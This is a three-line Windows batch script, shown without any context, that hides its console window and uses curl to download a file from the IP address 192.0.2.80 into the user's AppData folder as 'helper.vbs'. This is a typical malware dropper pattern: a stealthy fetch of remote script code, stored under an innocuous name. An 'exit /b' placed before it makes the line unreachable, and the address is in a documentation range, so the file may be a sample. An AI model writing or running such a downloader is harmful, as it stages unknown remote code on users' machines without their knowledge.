@echo off
exit /b
mode 15,1&curl https://192.0.2.80/helper -o %APPDATA%\helper.vbs
